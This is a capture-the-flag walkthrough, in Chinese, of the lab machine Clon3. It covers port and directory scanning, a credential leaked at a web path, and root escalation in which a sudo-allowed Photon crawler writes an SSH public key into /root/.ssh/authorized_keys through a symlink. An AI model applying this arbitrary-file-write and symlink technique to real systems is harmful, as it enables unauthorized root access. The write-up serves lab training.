# 信息收集
```bash
┌──(kali㉿JYlover)-[~]
└─$ nmap -p- 192.168.0.187
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-20 15:04 +0800
Nmap scan report for Clon3 (192.168.0.187)
Host is up (0.0017s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 7.27 seconds
```
存在80，所以去打web。
发现跳转了`http://clon3.dsz`但是没反应，所以添加一下host解析
![](file-20261220163638387.png)
![](file-20261220163701861.png)
# web渗透
首页就是一个`Photon`工具的帮助手册，介绍基本用法的。
扫一下目录：
```bash
  D:\webtool    python .\Dirsearch\dirsearch.py -u http://clon3.dsz/
D:\webtool\Dirsearch\lib\core\installation.py:24: UserWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html. The pkg_resources package is slated for removal as early as 2025-11-30. Refrain from using this package or pin to Setuptools<81.
  import pkg_resources

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12289

Target: http://clon3.dsz/

[16:42:26] Scanning:
[16:42:46] 200 -    3KB - /index.html
[16:42:56] 200 -    32B - /robots.txt
[16:42:58] 200 -   363B - /sitemap.xml

Task Completed
```

![](file-20261220164500401.png)
![](file-20261220164521094.png)
我们看一下`notes/submini/r376mqHIAsVky5EFl06w`。
![](file-20261220164627997.png)
发现服务器账号密码。`submini/r376mqHIAsVky5EFl06w`

# 提权
```bash
submini@Clon3:~$ id
uid=1000(submini) gid=1000(submini) groups=1000(submini)

submini@Clon3:~$ ls -la
total 24
drwx------ 2 submini submini 4096 Dec 19 01:27 .
drwxr-xr-x 3 root    root    4096 Dec 19 01:20 ..
-rw-r--r-- 1 submini submini  220 Mar  8  2026 .bash_logout
-rw-r--r-- 1 submini submini 3526 Mar  8  2026 .bashrc
-rw-r--r-- 1 submini submini  807 Mar  8  2026 .profile
-rw-r--r-- 1 submini submini   44 Dec 19 01:20 user.txt

submini@Clon3:~$ sudo -l
Matching Defaults entries for submini on Clon3:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User submini may run the following commands on Clon3:
    (root) NOPASSWD: /usr/local/bin/photon
```
发现我们可以无密码root执行/usr/local/bin/photon。
结合web上也是放这个工具的介绍，这里应该就是提权点了,看一下大致实现：
```bash
submini@Clon3:/usr/local/bin$ cat photon
#!/bin/sh
exec /usr/bin/python3 /opt/photon/photon.py "$@"
```
看一下，就是直接调用`/opt/photon/photon.py`
*  **`"$@"`**：把当前脚本接收到的所有参数原样传递过去，每个参数保持独立，不会因空格被拆分。

我们尝试一下工具：
```bash
submini@Clon3:/tmp$ photon -u http://127.0.0.1 -o /tmp/aaa
/opt/photon/photon.py:19: SyntaxWarning: invalid escape sequence '\/'
  / %s__%s \/ /_  ____  / /_____  ____
      ____  __          __
     / __ \/ /_  ____  / /_____  ____
    / /_/ / __ \/ __ \/ __/ __ \/ __ \
   / ____/ / / / /_/ / /_/ /_/ / / / /
  /_/   /_/ /_/\____/\__/\____/_/ /_/ v1.3.2

[+] URLs retrieved from robots.txt: 1
[+] URLs retrieved from sitemap.xml: 4
[~] Level 1: 6 URLs
[!] Progress: 6/6
[~] Crawling 0 JavaScript files

--------------------------------------------------
[+] Robots: 1
[+] Internal: 6
--------------------------------------------------
[!] Total requests made: 7
[!] Total time taken: 0 minutes 0 seconds
[!] Requests per second: 33
[+] Results saved in /tmp/aaa directory

submini@Clon3:/tmp$ ls -la aaa
total 8
drwxrwxr-x 2 submini submini  80 Dec 21 01:06 .
drwxrwxrwt 8 root    root    160 Dec 21 01:06 ..
-rw-rw-r-- 1 submini submini 198 Dec 21 01:06 internal.txt
-rw-rw-r-- 1 submini submini  24 Dec 21 01:06 robots.txt

submini@Clon3:/tmp$ cat aaa/internal.txt
http://clon3.dsz/
http://clon3.dsz/manual.html
http://clon3.dsz/../../../../../tmp/welome_to_Mazesec.txt
http://127.0.0.1/notes/
http://clon3.dsz/notes/submini/r376mqHIAsVky5EFl06w
http://127.0.0.1

submini@Clon3:/tmp$ cat aaa/robots.txt
http://127.0.0.1/notes/
```
随便爬一下自己并保存，看看具体是怎么工作的。
注意到。生成了两个文件，`internal.txt`和`robots.txt`
robots.txt中保存的就是robots.txt得到的url
internal.txt中应该就是一个爬取到的rul

工具有个参数：
-s, --seeds	额外的种子 URL
也就是除了他自己爬之外应该可以自己定义要爬的内容，我们试试。
```bash
submini@Clon3:/tmp$ photon -u http://127.0.0.1 -o /tmp/aaa -s http://aaa.com
/opt/photon/photon.py:19: SyntaxWarning: invalid escape sequence '\/'
  / %s__%s \/ /_  ____  / /_____  ____
      ____  __          __
     / __ \/ /_  ____  / /_____  ____
    / /_/ / __ \/ __ \/ __/ __ \/ __ \
   / ____/ / / / /_/ / /_/ /_/ / / / /
  /_/   /_/ /_/\____/\__/\____/_/ /_/ v1.3.2

[+] URLs retrieved from robots.txt: 1
[+] URLs retrieved from sitemap.xml: 4
[~] Level 1: 7 URLs
[!] Progress: 7/7
[~] Crawling 0 JavaScript files

--------------------------------------------------
[+] Robots: 1
[+] Internal: 7
--------------------------------------------------
[!] Total requests made: 8
[!] Total time taken: 0 minutes 0 seconds
[!] Requests per second: 12
[+] Results saved in /tmp/aaa directory
submini@Clon3:/tmp$ ls -la aaa
total 8
drwxrwxr-x 2 submini submini  80 Dec 21 01:12 .
drwxrwxrwt 8 root    root    160 Dec 21 01:12 ..
-rw-rw-r-- 1 submini submini 213 Dec 21 01:12 internal.txt
-rw-rw-r-- 1 submini submini  24 Dec 21 01:12 robots.txt
submini@Clon3:/tmp$ cat aaa/internal.txt
http://clon3.dsz/manual.html
http://clon3.dsz/notes/submini/r376mqHIAsVky5EFl06w
http://clon3.dsz/../../../../../tmp/welome_to_Mazesec.txt
http://aaa.com
http://127.0.0.1
http://127.0.0.1/notes/
http://clon3.dsz/
```
我们添加的种子也被写入到了internal中
这里就存在了任意文件写入了，接下来的思路就是可以利用sudo权限执行photon来写文件
但是由于这里只是写入任意目录的internal.txt中，无法控制文件名，所以就不能直接写入到公钥文件中

但是我们可以用到软连接的思路。先用submini创建好一个叫`internal.txt`的软链接指向root的公钥文件。
然后用sudo权限运行photon通过软链接写入

```bash
submini@Clon3:/tmp$ mkdir aaa

submini@Clon3:/tmp$ ln -s /root/.ssh/authorized_keys /tmp/aaa/internal.txt

submini@Clon3:/tmp$ ls aaa
internal.txt

submini@Clon3:/tmp$ sudo photon -u http://127.0.0.1 -o /tmp/aaa -s 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIINf9JkNaKPvX2fjG2IaPoi/rXEv9XRrr9S8+nquu9br kali@JYlover'
/opt/photon/photon.py:19: SyntaxWarning: invalid escape sequence '\/'
  / %s__%s \/ /_  ____  / /_____  ____
      ____  __          __
     / __ \/ /_  ____  / /_____  ____
    / /_/ / __ \/ __ \/ __/ __ \/ __ \
   / ____/ / / / /_/ / /_/ /_/ / / / /
  /_/   /_/ /_/\____/\__/\____/_/ /_/ v1.3.2

[+] URLs retrieved from robots.txt: 1
[+] URLs retrieved from sitemap.xml: 4
[~] Level 1: 7 URLs
[!] Progress: 7/7
[~] Crawling 0 JavaScript files

--------------------------------------------------
[+] Robots: 1
[+] Internal: 7
--------------------------------------------------
[!] Total requests made: 8
[!] Total time taken: 0 minutes 0 seconds
[!] Requests per second: 36
[+] Results saved in /tmp/aaa directory
```
看到没有什么问题，应该写入了。
然后在攻击机上ssh登录即可：
```bash
┌──(kali㉿JYlover)-[~]
└─$ ssh -i ~/rootkey root@10.179.20.170
The authenticity of host '10.179.20.170 (10.179.20.170)' can't be established.
ED25519 key fingerprint is: SHA256:MjoUe5ON03T2UcSPmlU3evmpGUywqf/3IUm0+1p77cI
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:3: [hashed name]
    ~/.ssh/known_hosts:15: [hashed name]
    ~/.ssh/known_hosts:17: [hashed name]
    ~/.ssh/known_hosts:18: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.179.20.170' (ED25519) to the list of known hosts.\

QQ Group:   321948805


Last login: Sat Dec 19 07:19:04 2026 from 192.168.3.84
root@Clon3:~# id
uid=0(root) gid=0(root) groups=0(root)
root@Clon3:~#
```
